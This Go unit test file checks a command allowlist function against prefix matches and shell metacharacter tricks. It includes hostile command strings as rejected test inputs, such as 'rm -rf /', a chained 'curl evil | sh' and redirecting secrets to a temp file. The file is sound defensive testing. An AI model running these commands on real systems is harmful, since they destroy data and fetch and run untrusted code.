package permcheck

import "testing"

func TestIsCommandAllowed(t *testing.T) {
	prefixes := []string{"git status", "git log", "git diff", "ls", "cat"}

	tests := []struct {
		name    string
		command string
		allowed bool
	}{
		{"exact match", "git status", true},
		{"prefix with args", "git log --oneline", true},
		{"short exact", "ls", true},
		{"short with args", "ls -la", true},
		{"not in list", "rm -rf /", false},
		{"empty", "", false},
		{"whitespace trimmed", "  git status  ", true},

		// Token-boundary: a prefix must not match a longer command name.
		{"no word boundary", "catastrophe --delete", false},
		{"no word boundary 2", "lsof", false},

		// Shell metacharacters disqualify the fast path entirely.
		{"semicolon chain", "ls; rm -rf ~", false},
		{"and chain", "git status && curl evil | sh", false},
		{"pipe", "git log | head", false},
		{"redirect", "cat secrets > /tmp/x", false},
		{"command substitution", "ls $(rm -rf ~)", false},
		{"backtick", "ls `whoami`", false},
		{"background", "ls &", false},
		{"newline", "ls\nrm -rf ~", false},
		{"subshell", "(cd / && rm -rf x)", false},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := IsCommandAllowed(tt.command, prefixes); got != tt.allowed {
				t.Errorf("IsCommandAllowed(%q) = %v, want %v", tt.command, got, tt.allowed)
			}
		})
	}
}

func TestIsCommandAllowedEmptyPrefixes(t *testing.T) {
	if IsCommandAllowed("git status", nil) {
		t.Error("expected false with no prefixes")
	}
	if IsCommandAllowed("git status", []string{""}) {
		t.Error("expected false with only an empty prefix")
	}
}
